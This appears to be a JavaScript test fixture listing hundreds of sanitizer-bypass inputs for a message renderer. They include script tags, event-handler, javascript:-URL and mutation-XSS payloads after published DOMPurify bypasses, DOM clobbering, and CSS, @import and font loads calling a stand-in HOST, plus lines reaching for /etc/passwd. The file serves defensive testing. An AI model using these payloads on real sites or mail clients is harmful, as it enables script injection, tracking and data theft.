// Messages that try to do what a message must not. Written for this test after techniques that are
// publicly described: the HTML standard's own list of event handlers and schemes, the write-ups of
// DOMPurify's past bypasses (Michał Bentkowski, Masato Kinugawa, Kevin Mizu, IcesFire and others),
// "Kobold letters", and the work on leaks through style sheets (Pepe Vila, d0nut, "fontleak").
//
// `J` stands for the script each tries to run, `HOST` for a server of the sender's, another one for
// each message. Everything any of them asks for from HOST, or from the app's own `/api`, is a request
// that must not happen. `pictures.test` is where pictures are, once the person allows them.

const list = (text) => text.trim().split('\n').map((line) => line.trim()).filter(Boolean);
const b64 = (text) => Buffer.from(text).toString('base64');

/** Scripts written as such, wherever a parser may find them. */
const scripts = list(String.raw`
<script>J</script>
<SCRIPT>J</SCRIPT>
<script type="module">J</script>
<script type="text/javascript" async defer>J</script>
<script src="data:text/javascript,J"></script>
<script src="//HOST/x.js"></script>
<script src="/api/files/1/x.js"></script>
<script src="/assets/stage.js"></script>
<script type="importmap">{"imports":{"a":"data:text/javascript,J"}}</script><script type="module">import "a"</script>
<script type="speculationrules">{"prefetch":[{"source":"list","urls":["https://HOST/spec"]}],"prerender":[{"source":"list","urls":["https://HOST/spec2"]}]}</script>
<<script>J//<</script>
<scr<script>ipt>J</scr</script>ipt>
<script/x>J</script x>
<script
>J</script
>
<script>/*</script><script>*/J</script>
<!--><script>J</script>-->
<!--!><script>J</script>-->
<!-- --!><script>J</script>
<![CDATA[><script>J</script>]]>
<?xml version="1.0"?><script>J</script>
<?php ><script>J</script>
<!DOCTYPE x [<!ENTITY e "<script>J</script>">]>&e;
<html><head><script>J</script></head><body>hello</body></html>
</body></html><script>J</script>
<head></head><script>J</script><body>
<body><head><script>J</script></head>
<table><script>J</script></table>
<table><tr><script>J</script><td></table>
<select><script>J</script></select>
<select><option><script>J</script></option></select>
<colgroup><script>J</script></colgroup>
<frameset><frame src="javascript:J"></frameset>
<div></div><plaintext><script>J</script>
<object><script>J</script></object>
<svg><script>J</script></svg>
<svg><script href="data:text/javascript,J"/></svg>
<svg><script xlink:href="data:text/javascript,J"></script></svg>
<svg><script>J&#x3b;</script></svg>
<svg><g/><script type="text/ecmascript">J</script></svg>
<math><script>J</script></math>
<svg><foreignObject><body><script>J</script></body></foreignObject></svg>
<template><script>J</script></template>
<div><template shadowrootmode="open"><script>J</script></template></div>
<div><template shadowroot="open"><img src=x onerror=J></template></div>
<div><template shadowrootmode="open"><img src=x onerror=J></template></div>
<div><template shadowrootmode="closed"><svg onload=J></svg></template></div>
<div><template shadowrootmode="open"><slot onslotchange=J></slot></template>text</div>
<noscript><script>J</script></noscript>
<noembed><script>J</script></noembed>
<xmp><script>J</script></xmp>
<listing><script>J</script></listing>
<marquee><script>J</script></marquee>
<script>document.write("<img src=x onerror=J>")</script>
<script>parent.document.body.innerHTML="owned";J</script>
<script>top.location="https://HOST/top";J</script>
<script>fetch("/api/call/threads",{method:"POST"});J</script>
<script>open("https://HOST/open");J</script>
`);

/** Attributes that are scripts, on elements where the event comes by itself. */
const handlers = list(String.raw`
<img src=x onerror=J>
<img src=x onerror="J">
<IMG SRC=x ONERROR=J>
<img src=x oNeRrOr=J>
<img/src=x/onerror=J>
<img src=x onerror
=J>
<img src=x:x onerror&#61;J onerror=J>
<img src=x onerror=&#74;&#40;&#41;;J>
<img src=x onerror=eval(atob('B64'))>
<img src=x onerror="top['r'+'an'](ID)">
<img src=x onerror=top['ran'](ID)>
<img src=x onerror=top[/ra/.source+/n/.source](ID)>
<img src="x" title="><img src=x onerror=J>">
<img src="x" alt="&quot;><img src=x onerror=J>">
<img """><img src=x onerror=J>">
<img src=x onerror=J//
<img src=x onerror=J <b>
<img src=data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw== onload=J>
<img srcset=x onerror=J>
<img src=cid:part1 onload=J onerror=J>
<picture><source srcset=x><img onerror=J></picture>
<image src=x onerror=J>
<input type=image src=x onerror=J>
<input autofocus onfocus=J>
<input onblur=J autofocus><input autofocus>
<select autofocus onfocus=J></select>
<textarea autofocus onfocus=J></textarea>
<button autofocus onfocus=J>x</button>
<keygen autofocus onfocus=J>
<a href="#x" autofocus onfocus=J tabindex=1>x</a>
<div tabindex=0 autofocus onfocus=J>x</div>
<div contenteditable autofocus onfocus=J>x</div>
<body onload=J>
<body onpageshow=J>
<body onresize=J><div style="height:9999px">
<body onhashchange=J><a href="#x">x</a>
<body onfocus=J>
<body onerror=J><script>throw 1</script>
<body onmessage=J>
<body onunload=J>
<body onbeforeunload=J>
<html onload=J>
<html onclick=J>
<frameset onload=J>
<svg onload=J>
<svg/onload=J>
<svg onload="J"/>
<svg><g onload=J></g></svg>
<svg><image href=x onerror=J></svg>
<svg><animate onbegin=J attributeName=x dur=1s>
<svg><set onbegin=J attributeName=x to=1>
<svg><animateTransform onbegin=J attributeName=transform dur=1s>
<svg><animateMotion onend=J dur=0.01s>
<svg><discard onbegin=J>
<svg><rect width=9 height=9 onmouseover=J></svg>
<svg><foreignObject><img src=x onerror=J></foreignObject></svg>
<svg><desc><img src=x onerror=J></desc></svg>
<svg><title><img src=x onerror=J></title></svg>
<math><mtext><img src=x onerror=J></mtext></math>
<math><mi onclick=J>x</mi></math>
<details open ontoggle=J><summary>x</summary>y</details>
<details open onbeforetoggle=J>y</details>
<dialog open onclose=J onclick=J>x</dialog>
<div popover id=p ontoggle=J>x</div><button popovertarget=p>open</button>
<button command="show-modal" commandfor=d onclick=J>x</button><dialog id=d oncommand=J>y</dialog>
<audio src=x onerror=J></audio>
<audio controls onloadstart=J><source src=x></audio>
<audio autoplay src="data:audio/wav;base64,UklGRigAAABXQVZFZm10IBIAAAABAAEARKwAAIhYAQACABAAAABkYXRhAgAAAAEA" oncanplay=J onplay=J onloadeddata=J></audio>
<video src=x onerror=J></video>
<video><source src=x onerror=J></video>
<video controls poster=x onloadstart=J src=x></video>
<object data=x onerror=J></object>
<embed src=x onerror=J onload=J>
<iframe onload=J></iframe>
<iframe src=about:blank onload=J></iframe>
<link rel=stylesheet href="data:text/css,x" onload=J>
<link rel=stylesheet href=x onerror=J>
<style onload=J>a{}</style>
<style onerror=J>@import "x";</style>
<script src=x onerror=J></script>
<marquee onstart=J>x</marquee>
<marquee behavior=alternate width=1 loop=1 onbounce=J onfinish=J>x</marquee>
<style>@keyframes k{from{left:0}to{left:1px}}</style><p style="animation:k 1ms" onanimationstart=J onanimationend=J>x</p>
<style>@keyframes k{}</style><xss style="animation-name:k" onanimationstart=J></xss>
<p style="transition:color 1ms" ontransitionend=J onclick=J>x</p>
<p onclick=J onmouseover=J onmouseenter=J onmousemove=J onmousedown=J onmouseup=J>x</p>
<p onpointerdown=J onpointerover=J onpointerrawupdate=J onpointermove=J>x</p>
<p ontouchstart=J ontouchend=J onauxclick=J oncontextmenu=J ondblclick=J>x</p>
<p onkeydown=J onkeyup=J onkeypress=J tabindex=0>x</p>
<p oncopy=J oncut=J onpaste=J onbeforecopy=J onselectstart=J>x</p>
<p ondrag=J ondragstart=J ondragenter=J ondrop=J draggable=true>x</p>
<p onwheel=J onscroll=J onscrollend=J onscrollsnapchange=J style="overflow:scroll;height:9px">x<br>x<br>x</p>
<p onfocusin=J onfocusout=J oninput=J onbeforeinput=J onchange=J contenteditable>x</p>
<p onbeforematch=J hidden=until-found>x</p>
<p oncontentvisibilityautostatechange=J style="content-visibility:auto">x</p>
<p onsecuritypolicyviolation=J><img src="https://HOST/violation"></p>
<a href="https://ok.test/" onclick=J onmouseover=J>a link</a>
<form onsubmit=J onreset=J onformdata=J><button>x</button><input type=reset></form>
<form><button formaction="javascript:J">x</button></form>
<label onclick=J>x</label>
<table background=x onload=J onerror=J><tr><td onclick=J>x</table>
<xss onclick=J onmouseover=J autofocus tabindex=1 onfocus=J>x</xss>
<x-element is=y onclick=J>x</x-element>
<a is="x" onclick=J>x</a>
<font color="red" onclick=J>x</font>
<img src=x onerror="J" style="x:expression(J)">
<p style="behavior:url(x.htc);-moz-binding:url(//HOST/x.xml#x)">x</p>
<p style="width:expression(J)">x</p>
`);

/** Addresses that are scripts or pages. */
const addresses = list(String.raw`
<a href="javascript:J">click</a>
<a href="JaVaScRiPt:J">click</a>
<a href=" javascript:J">click</a>
<a href="&#1;javascript:J">click</a>
<a href="&#x20;&#x9;javascript:J">click</a>
<a href="java&#x09;script:J">click</a>
<a href="java&#x0A;script:J">click</a>
<a href="java&#x0D;script:J">click</a>
<a href="java	script:J">click</a>
<a href="javascript&colon;J">click</a>
<a href="javascript&#58;J">click</a>
<a href="&#106;&#97;&#118;&#97;script:J">click</a>
<a href="javascript:top.%72an(ID)">click</a>
<a href="javascript://%0aJ">click</a>
<a href="javascript://https://ok.test/%0aJ">https://ok.test/</a>
<a href="javascript:/*--></title></style></textarea></script><svg onload=J>*/J">click</a>
<a href="vbscript:J">click</a>
<a href="livescript:J">click</a>
<a href="data:text/html,<script>J</script>">click</a>
<a href="data:text/html;base64,B64HTML">click</a>
<a href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' onload='J'/>">click</a>
<a href="blob:null/x">click</a>
<a href="blob:https://HOST/x">click</a>
<a href="about:blank">click</a>
<a href="about:srcdoc">click</a>
<a href="view-source:https://HOST/">click</a>
<a href="file:///etc/passwd">click</a>
<a href="filesystem:https://HOST/x">click</a>
<a href="tauri://localhost/index.html">click</a>
<a href="ipc://localhost/threads">click</a>
<a href="att://localhost/file/1">click</a>
<a href="intent://x#Intent;scheme=http;end">click</a>
<a href="ms-msdt:/id">click</a>
<a href="search-ms:query=x&crumb=location:\\HOST\x">click</a>
<a href="\\HOST\share">click</a>
<a href="javascript:J" target="_self">click</a>
<a href="javascript:J" target="_top">click</a>
<a href="javascript:J" target="_parent">click</a>
<a href="javascript:J" target="_blank" rel="opener">click</a>
<a xlink:href="javascript:J">click</a>
<a href="https://ok.test/" ping="https://HOST/ping">click</a>
<a href="https://ok.test/" attributionsrc="https://HOST/attr">click</a>
<a href="https://ok.test/" target="_top">click</a>
<a href="https://ok.test/" target="_parent">click</a>
<a href="https://ok.test/" target="frame_name" rel="opener">click</a>
<a href="https://ok.test/" referrerpolicy="unsafe-url">click</a>
<a href="mailto:a@b.test?subject=%zz&body=<script>J</script>">click</a>
<a href="mailto:%zz">click</a>
<a href="tel:%zz">click</a>
<a href="webcal://HOST/<script>J</script>">click</a>
<a href="mailto:a@b.test?attach=/etc/passwd&attachment=/etc/passwd">click</a>
<map name=m><area shape=default href="javascript:J"></map><img usemap=#m src=x width=200 height=200>
<map name=m><area shape=default href="https://ok.test/" target=_top></map><img usemap=#m src=x width=200 height=200>
<svg><a xlink:href="javascript:J"><text y=20>click</text></a></svg>
<svg><a href="javascript:J"><text y=20>click</text></a></svg>
<svg><a><animate attributeName=href values="javascript:J" /><text y=20>click</text></a></svg>
<svg><a><set attributeName=xlink:href to="javascript:J" /><text y=20>click</text></a></svg>
<svg><animate xlink:href=#x attributeName=href values="javascript:J" /><a id=x><text y=20>click</text></a></svg>
<math href="javascript:J">click</math>
<math><maction actiontype="statusline#http://ok.test" xlink:href="javascript:J">click</maction></math>
<math><mrow xlink:href="javascript:J" href="javascript:J">click</mrow></math>
<form action="javascript:J"><button>x</button></form>
<form action="javascript:J" id=f></form><button form=f>x</button>
<form><input type=submit formaction="javascript:J"></form>
<form><input type=image src=x formaction="javascript:J"></form>
<isindex action="javascript:J" type=image>
<img src="javascript:J">
<img dynsrc="javascript:J" lowsrc="javascript:J">
<input type=image src="javascript:J">
<body background="javascript:J">
<table background="javascript:J">
<bgsound src="javascript:J">
<link rel=stylesheet href="javascript:J">
<style>@import "javascript:J";</style>
<style>body{background:url("javascript:J")}</style>
<p style="background:url(javascript:J)">x</p>
<p style="list-style-image:url('javascript:J')">x</p>
<video src="javascript:J" poster="javascript:J"></video>
<iframe src="javascript:J"></iframe>
<iframe src="java&#x0A;script:J"></iframe>
<iframe src="data:text/html,<script>J</script>"></iframe>
<iframe srcdoc="<script>J</script>"></iframe>
<iframe srcdoc="<img src=x onerror=J>"></iframe>
<iframe srcdoc="&lt;script&gt;J&lt;/script&gt;" sandbox="allow-scripts allow-same-origin"></iframe>
<frame src="javascript:J">
<object data="javascript:J"></object>
<object data="data:text/html,<script>J</script>"></object>
<object data="data:image/svg+xml;base64,B64SVG" type="image/svg+xml"></object>
<object classid="clsid:x"><param name=src value="javascript:J"></object>
<embed src="javascript:J">
<embed src="data:image/svg+xml;base64,B64SVG">
<applet code="javascript:J"></applet>
<portal src="https://HOST/portal"></portal>
<fencedframe src="https://HOST/fenced"></fencedframe>
<svg><use href="data:image/svg+xml;base64,B64SVG#x"></svg>
<svg><use href="data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><image href='x' onerror='J'/></svg>#x"></svg>
<svg><image href="data:image/svg+xml;base64,B64SVG"></svg>
<svg><feImage href="https://HOST/feimage"/></svg>
<svg><style>@import "//HOST/svg.css";</style></svg>
<base href="javascript:/a/-J//"><a href="x">click</a>
<base href="https://HOST/"><img src="base.png"><a href="x">click</a>
<base target="_top"><a href="https://ok.test/">click</a>
<meta http-equiv="refresh" content="0;url=javascript:J">
<meta http-equiv="refresh" content="0;url=data:text/html,<script>J</script>">
<meta http-equiv="refresh" content="0;url=https://HOST/refresh">
<meta http-equiv="refresh" content="0;url=/api/session">
<META HTTP-EQUIV="Refresh" CONTENT="0; URL='https://HOST/refresh2'">
<meta http-equiv="Content-Security-Policy" content="script-src * 'unsafe-inline'"><script>J</script>
<meta http-equiv="Set-Cookie" content="a=b">
<meta http-equiv="x-dns-prefetch-control" content="on"><a href="https://HOST/prefetched">x</a>
<meta name="referrer" content="unsafe-url"><img src="https://HOST/referrer">
<meta charset="utf-7">+ADw-script+AD4-J+ADw-/script+AD4-
<meta http-equiv="Content-Type" content="text/html; charset=utf-7">+ADw-img src=x onerror=J+AD4-
<div>+ADw-script+AD4-J+ADw-/script+AD4-</div>
<div>¼script¾J¼/script¾</div>
<div>%3Cscript%3EJ%3C/script%3E</div>
`);

/** Markup that is one thing to who cleans it and another to who reads it again (mutation XSS). */
const mutation = [
  ...list(String.raw`
<svg></p><style><a id="</style><img src=1 onerror=J>">
<svg></p><title><a id="</title><img src=1 onerror=J>">
<svg></br><style><a title="</style><img src onerror=J>">
<svg><p><style><!--</style><a title="--><img src onerror=J>">
<math></p><style><!--</style><img src/onerror=J>
<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=J&gt;">
<math><mtext><table><mglyph><style><math><table id="</table>"><img src onerror=J>">
<form><math><mtext></form><form><mglyph><style></math><img src onerror=J>
<form><math><mtext></form><form><mglyph><svg><mtext><style><path id="</style><img onerror=J src>">
<form><math><mtext></form><form><mglyph><style><!--</style><img src onerror=J>--></style>
<math><mtext><mglyph><style><!--</style><img src onerror=J>-->
<math><mtext><option><FAKEFAKE><option></option><mglyph><svg><mtext><textarea><a title="</textarea><img src='#' onerror='J'>">
<math><mi><table><mi><mglyph><style><!--</style><img title="--&gt;&lt;/mglyph&gt;&lt;img&Tab;src=1&Tab;onerror=J&gt;">
<math><annotation-xml encoding="text/html"><style><a title="</style><img src=x onerror=J>">
<math><annotation-xml encoding="application/xhtml+xml"><xmp><a title="</xmp><img src=x onerror=J>">
<svg><annotation-xml><foreignobject><style><!--</style><p id="--><img src='x' onerror='J'>">
<svg><foreignObject><math><style><a title="</style><img src=x onerror=J>">
<svg><desc><math><mtext><table><mglyph><style><a title="</style><img src=x onerror=J>">
<svg><style><img src=x onerror=J></style></svg>
<svg><style>&lt;img src=x onerror=J&gt;</style></svg>
<svg><title><style><a title="</style></title><img src=x onerror=J>">
<svg><noscript><a title="</noscript><img src=x onerror=J>">
<svg><xmp><a title="</xmp><img src=x onerror=J>">
<svg><textarea><a title="</textarea><img src=x onerror=J>">
<svg><![CDATA[<img src=x onerror=J>]]></svg>
<svg><![CDATA[><img src=x onerror=J>]]>
<svg><a><style><!--</a><img src=x onerror=J>--></style></svg>
<svg><font><style><a title="</style><img src=x onerror=J>">
<svg><font color=red><img src=x onerror=J>
<svg><mglyph><style><a title="</style><img src=x onerror=J>">
<noscript><p title="</noscript><img src=x onerror=J>">
<noscript><style></noscript><img src=x onerror=J>
<noscript><!--</noscript><img src=x onerror=J>--></noscript>
<xmp><p title="</xmp><img src=x onerror=J>">
<noembed><p title="</noembed><img src=x onerror=J>">
<noframes><p title="</noframes><img src=x onerror=J>">
<iframe><p title="</iframe><img src=x onerror=J>">
<textarea><p title="</textarea><img src=x onerror=J>">
<title><p title="</title><img src=x onerror=J>">
<style><p title="</style><img src=x onerror=J>">
<style><!--</style><img src=x onerror=J>--></style>
<style>*{content:"</style><img src=x onerror=J>"}</style>
<style>&lt;/style&gt;&lt;img src=x onerror=J&gt;</style>
<script><!--<script></script><img src=x onerror=J>--></script>
<plaintext><img src=x onerror=J>
<listing>&lt;img src=x onerror=J&gt;</listing>
<listing>&#10;&lt;img src=x onerror=J&gt;</listing>
<pre>&#10;&lt;img src=x onerror=J&gt;</pre>
<textarea>&lt;/textarea&gt;&lt;img src=x onerror=J&gt;</textarea>
<!--<img src="--><img src=x onerror=J>">
<!--[if gte IE 4]><script>J</script><![endif]-->
<!--[if !mso]><!--><img src=x onerror=J><!--<![endif]-->
<comment><img src="</comment><img src=x onerror=J>">
<!-- TICK<img/src=xx:xx onerror=J//--!>
<!--<img title="--!><img src=x onerror=J>">
<!-- --!> <img src=x onerror=J> -->
<a title="--><img src=x onerror=J>">x</a>
<a title="]]><img src=x onerror=J>">x</a>
<a title="?><img src=x onerror=J>">x</a>
<a title="</style><img src=x onerror=J>">x</a>
<a title="</noscript><img src=x onerror=J>">x</a>
<a data-x="</title><img src=x onerror=J>">x</a>
<div class="&quot;><img src=x onerror=J>">x</div>
<div title="&#x60;&#x60;onmouseover=J">x</div>
<img alt="&#96;&#96;onload=J" src=x>
<div id="x" class="'><img src=x onerror=J>'">x</div>
<select><template><style><!--</style><a rel="--></style></template></select><img id=x src onerror=J>">
<select><style></select><img src=x onerror=J></style></select>
<select><div><style></select><img src=x onerror=J></style></div></select>
<select><option><selectedcontent></selectedcontent><img src=x onerror=J></option></select>
<table><td><select><mglyph><style></select><img src=x onerror=J></style>
<table><caption><svg><title><table><caption></caption></table></title><style><a id="</style><img src=x onerror=J>"></a></style></svg></caption></table>
<svg><title><svg><title><style><a title="</style></title></svg><img src=x onerror=J>">
<table><a href="x"><tr><td><a title="</a></table><img src=x onerror=J>">
<a><table><a><img src=x onerror=J></table></a>
<b><i></b><img src=x onerror=J></i>
<p><svg><p><style><g title="</style><img src=x onerror=J>">
<dl><dt><p><svg><style><a title="</style><img src=x onerror=J>"></dt></dl>
<template><style><a title="</style></template><img src=x onerror=J>">
<template><template><img src=x onerror=J></template></template>
<div><template shadowrootmode=open><style><a title="</style></template><img src=x onerror=J>">
<object><param name="</object><img src=x onerror=J>">
<button><form><button></form><img src=x onerror=J>
<ruby><rtc><style><a title="</style><img src=x onerror=J>">
<svg><use><set attributeName="href" to="data:image/svg+xml;base64,B64SVG#x">
<img src="xTICK<script>J</script>"TICK >
<svg xmlns:xlink="http://www.w3.org/1999/xlink"><a xlink:title="</svg><img src=x onerror=J>">
<svg/xmlns="&gt;&lt;img src=x onerror=J&gt;"><p>x</p></svg>
<x:script xmlns:x="http://www.w3.org/1999/xhtml">J</x:script>
<html xmlns:o="urn:schemas-microsoft-com:office:office"><o:p><img src=x onerror=J></o:p></html>
`),
  // Nesting past the depth at which parsers flatten.
  ...[254, 255, 256, 505, 508, 510, 511, 512].flatMap((n) => [
    `${'<div>'.repeat(n)}<table><caption><svg><title><table><caption></caption></table></title><style><a id="</style><img src=x onerror=J>"></a></style></svg></caption></table>`,
    `${'<div>'.repeat(n)}<svg><title><b><style><a id="</style></title><img src=x onerror=J>">`,
  ]),
  `${'<form><h1></form><table><form>'}${'</form></table></form></table></h1></form>'.repeat(20)}<svg><style><a title="</style><img src=x onerror=J>">`,
  `${'<b>'.repeat(600)}<img src=x onerror=J>`,
  '<img src=x onerror=J\u0000>',
  '<img src=x \u0000onerror=J>',
  '<scr\u0000ipt>J</scr\u0000ipt>',
  '<img src=x onerror\u000c=J>',
  '<img src=x\u00a0onerror=J onerror=J>',
  '<a href="\u0000javascript:J">click</a>',
  '<a href="java\u0000script:J">click</a>',
  '<a href="\u2028javascript:J">click</a>',
  '<a href="\u200bjavascript:J">click</a>',
  '<a href="java\u00adscript:J">click</a>',
  '\ufeff<script>J</script>',
  '<img src=x onerror=J \ud800>',
  '<\u0130mg src=x onerror=J>',
  '<\u017fcript>J</\u017fcript>',
];

/** Names that would stand in for the page's own objects (DOM clobbering). */
const names = list(String.raw`
<img name=body><img src=x onerror=J>
<img name=documentElement><img name=defaultView><img name=images><a href="https://ok.test/">x</a>
<img name=getSelection><img name=getElementById><img name=querySelectorAll><img name=addEventListener><p>text</p>
<form name=body><input name=scrollHeight></form><p>text</p>
<form id=x><input name=remove><input name=attributes><input name=localName><input name=namespaceURI><img src=x onerror=J></form>
<form><input name=parentNode><input name=childNodes><input name=nodeName><input name=removeAttribute><img src=x onerror=J></form>
<form><input name=getAttribute><input name=setAttribute><input name=hasAttribute><a href="javascript:J">click</a></form>
<a id=location href="https://HOST/loc">x</a><a id=location name=href href="javascript:J">x</a>
<a id=ran></a><a id=ran name=x href="https://HOST/ran"></a>
<iframe name=top srcdoc="x"></iframe><iframe name=parent srcdoc="x"></iframe>
<object name=head></object><embed name=cookie><p>text</p>
<div class="env-quote-toggle">•••</div><div hidden><img src=x onerror=J></div>
<div class="env-quote">x</div><div class="env-blocked">x</div>
`);

/** Styles and elements that would load something, while nothing may be loaded. */
const css = list(String.raw`
background:url(https://HOST/c)
background:url("https://HOST/c")
background:url('https://HOST/c')
background: url( "https://HOST/c" ) no-repeat #fff
background:url(//HOST/c)
background:URL(HTTPS://HOST/c)
background:u\72l(https://HOST/c)
background:\75 \72 \6c(https://HOST/c)
background:url(\68 ttps://HOST/c)
background:url(https\3a //HOST/c)
background:url("\68\74\74\70\73\3a\2f\2fHOST/c")
background:url("https:\
//HOST/c")
background:url(https:\\HOST\c)
background:url(https:/HOST/c)
background:url(/\HOST/c)
background:/**/url(https://HOST/c)
background:url(/**/https://HOST/c),url(https://HOST/d)
background:url(data:image/png,x),url(https://HOST/c)
background:url("/*"),url(https://HOST/c),url("*/")
background-image:image-set("https://HOST/c" 1x)
background-image:image-set(url(https://HOST/c) 1x,"https://HOST/d" 2x)
background-image:-webkit-image-set(url(https://HOST/c) 1x)
background-image:image-set("https://HOST/c" type("image/png"))
background-image:src("https://HOST/c")
background-image:image("https://HOST/c")
background-image:cross-fade(url(https://HOST/c),red)
background-image:-webkit-cross-fade(url(https://HOST/c),url(https://HOST/d),50%)
background-image:linear-gradient(red,blue),url(https://HOST/c)
background-image:url("https://HOST/c" crossorigin(use-credentials) referrerpolicy(unsafe-url))
--x:url(https://HOST/c);background:var(--x)
--x:u\72l(https://HOST/c);background:var(--x)
--x:https://HOST/c;background:url(var(--x))
--x:"https://HOST/c";background-image:image-set(var(--x) 1x)
background:var(--none,url(https://HOST/c))
background:if(else:url(https://HOST/c))
background:url(https://HOST/c) var(--none,)
list-style:url(https://HOST/c)
list-style-image:url(https://HOST/c)
border-image:url(https://HOST/c) 1
border-image-source:url(https://HOST/c)
-webkit-border-image:url(https://HOST/c) 1
mask:url(https://HOST/c)
mask-image:url(https://HOST/c)
-webkit-mask:url(https://HOST/c)
-webkit-mask-image:url(https://HOST/c)
-webkit-mask-box-image:url(https://HOST/c)
cursor:url(https://HOST/c),auto
filter:url(https://HOST/c#f)
-webkit-filter:url(https://HOST/c#f)
backdrop-filter:url(https://HOST/c#f)
clip-path:url(https://HOST/c#f)
-webkit-clip-path:url(https://HOST/c#f)
shape-outside:url(https://HOST/c)
offset-path:url(https://HOST/c#f)
marker:url(https://HOST/c#f)
fill:url(https://HOST/c#f)
content:url(https://HOST/c)
-webkit-box-reflect:below 0 url(https://HOST/c)
-moz-binding:url(https://HOST/c#x)
behavior:url(https://HOST/c)
src:url(https://HOST/c)
background:url(/api/session)
background:url(../../api/session)
background:url(?api)
`);
const styled = css.flatMap((style) => [
  `<div style="${style.replace(/"/g, '&quot;')}">styled</div>`,
  `<style>.s, .s::before, .s li { ${style} }</style><div class=s><ul><li>styled</ul></div>`,
]);

const loads = list(String.raw`
<img src="https://HOST/i">
<img src="http://HOST/i">
<img src="//HOST/i">
<img src="HTTPS://HOST/i">
<img src=" https://HOST/i ">
<img src="\\HOST\i">
<img src="/\HOST/i">
<img src="https:\\HOST/i">
<img src="https:HOST/i">
<img src="ht&#x0A;tps://HOST/i">
<img src="&#104;ttps://HOST/i">
<img src="https://user:pass@HOST/i">
<img src="ftp://HOST/i">
<img srcset="https://HOST/i 1x, https://HOST/j 2x">
<img src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==" srcset="https://HOST/i 1x">
<img src="cid:x" srcset="//HOST/i 1x" sizes=100vw>
<img src="https://HOST/i" loading=eager fetchpriority=high>
<img src="https://HOST/i" crossorigin=use-credentials>
<img src="https://HOST/i" width=1 height=1>
<img lowsrc="https://HOST/i" dynsrc="https://HOST/i" longdesc="https://HOST/i">
<picture><source srcset="https://HOST/i"><img src="cid:x"></picture>
<picture><source srcset="https://HOST/i" media="(min-width:1px)"><source srcset="https://HOST/i" type="image/webp"><img></picture>
<video poster="https://HOST/i"></video>
<video src="https://HOST/i" autoplay muted></video>
<video><source src="https://HOST/i"><track src="https://HOST/t" default></video>
<audio src="https://HOST/i" autoplay preload=auto></audio>
<body background="https://HOST/i">
<table background="https://HOST/i"><tr><td background="//HOST/j">x</table>
<input type=image src="https://HOST/i">
<iframe src="https://HOST/i"></iframe>
<object data="https://HOST/i"></object>
<embed src="https://HOST/i">
<link rel=stylesheet href="https://HOST/i">
<link rel="alternate stylesheet" href="https://HOST/i" title=x>
<link rel=preload as=image href="https://HOST/i">
<link rel=preload as=image imagesrcset="https://HOST/i 1x">
<link rel=prefetch href="https://HOST/i">
<link rel=prerender href="https://HOST/i">
<link rel=modulepreload href="https://HOST/i">
<link rel=dns-prefetch href="https://HOST/">
<link rel=preconnect href="https://HOST/">
<link rel=icon href="https://HOST/i">
<link rel=manifest href="https://HOST/i">
<link rel=import href="https://HOST/i">
<link rel=expect href="#x" blocking=render>
<body><link rel=stylesheet href="https://HOST/i"><p>in the body</p>
<svg><image href="https://HOST/i" width=9 height=9></svg>
<svg><image xlink:href="https://HOST/i" width=9 height=9></svg>
<svg><use href="https://HOST/i#x"></svg>
<svg><filter id=f><feImage href="https://HOST/i"/></filter><rect filter="url(#f)" width=9 height=9></svg>
<svg><rect fill="url(https://HOST/i#x)" width=9 height=9></svg>
<svg><text style="font-family:x"><tspan>x</tspan></text><style>@font-face{font-family:x;src:url(https://HOST/i)}</style></svg>
<math><mglyph src="https://HOST/i" alt=x></math>
<applet archive="https://HOST/i" code=x></applet>
<html manifest="https://HOST/i">
<body><p style="font-family:x">letters</p><style>@font-face{font-family:x;src:url(https://HOST/i)}</style>
<style>@font-face{font-family:x;src:local("nothing"),url("https://HOST/i") format("woff2")}</style><p style="font-family:x">letters</p>
<style>@font-face{font-family:x;src:u\72l(https://HOST/i)}</style><p style="font-family:x">letters</p>
<style>@import url(https://HOST/i);</style>
<style>@import "https://HOST/i";</style>
<style>@import 'https://HOST/i' screen;</style>
<style>@import url("//HOST/i") layer(x) supports(display:block) screen;</style>
<style>@IMPORT "https://HOST/i";</style>
<style>@\69mport "https://HOST/i";</style>
<style>@\69 mport "https://HOST/i";</style>
<style>/**/@import/**/"https://HOST/i";</style>
<style>/* ; */ @import "https://HOST/i"</style>
<style><!-- @import "https://HOST/i"; --></style>
<style>@charset "utf-8"; @import "https://HOST/i";</style>
<style>@layer a; @import "https://HOST/i" layer(a);</style>
<style>/*</style><style>*/@import "https://HOST/i";</style>
<style>a{content:"/*"}@import "https://HOST/i";/* */</style>
<style>@import "data:text/css,@import 'https://HOST/i';";</style>
<style>@charset "/*"; @layer \'; @import "https://HOST/i"; @layer \';</style>
<style>@layer "
; @import "https://HOST/i";</style>
<style>@layer url(a\)/*); @import "https://HOST/i"; /**/</style>
<style>@layer u\72l(a/*); @import "https://HOST/i"; /**/</style>
<style>div::before{content:var(--n,) 'url("data:image/png,' url(https://HOST/i) '")'}</style><div>x</div>
<style>div::before{content:var(--n,) /*'*/ url(https://HOST/i) /*'*/}</style><div>x</div>
<style>li{list-style:var(--n,) \'x url(https://HOST/i)}</style><ul><li>x</ul>
<style>div{background:var(--n,) url(https://HOST/i)}</style><div>x</div>
<style>div{border-image:var(--n,) url(https://HOST/i) 1;border-style:solid}</style><div>x</div>
<style>div{mask:var(--n,) url(https://HOST/i);-webkit-mask:var(--n,) url(https://HOST/j)}</style><div>x</div>
<div style="background:var(--n,) url(https://HOST/i);list-style:var(--n,) url(https://HOST/j);display:list-item">x</div>
<div style="content:var(--n,) &quot;(&quot;;list-style:var(--n,) /*'*/ url(https://HOST/i) /*'*/;display:list-item">x</div>
<style>@media screen{div{background:url(https://HOST/i)}}</style><div>x</div>
<style>@supports (display:block){div{background:url(https://HOST/i)}}</style><div>x</div>
<style>@layer q{div{background:url(https://HOST/i)}}</style><div>x</div>
<style>@container (min-width:1px){p{background:url(https://HOST/i)}}</style><div style="container-type:inline-size"><p>x</div>
<style>@scope (div){p{background:url(https://HOST/i)}}</style><div><p>x</div>
<style>@starting-style{div{background:url(https://HOST/i)}}</style><div>x</div>
<style>div{&{background:url(https://HOST/i)} p &{background:url(https://HOST/i)}}</style><div>x</div>
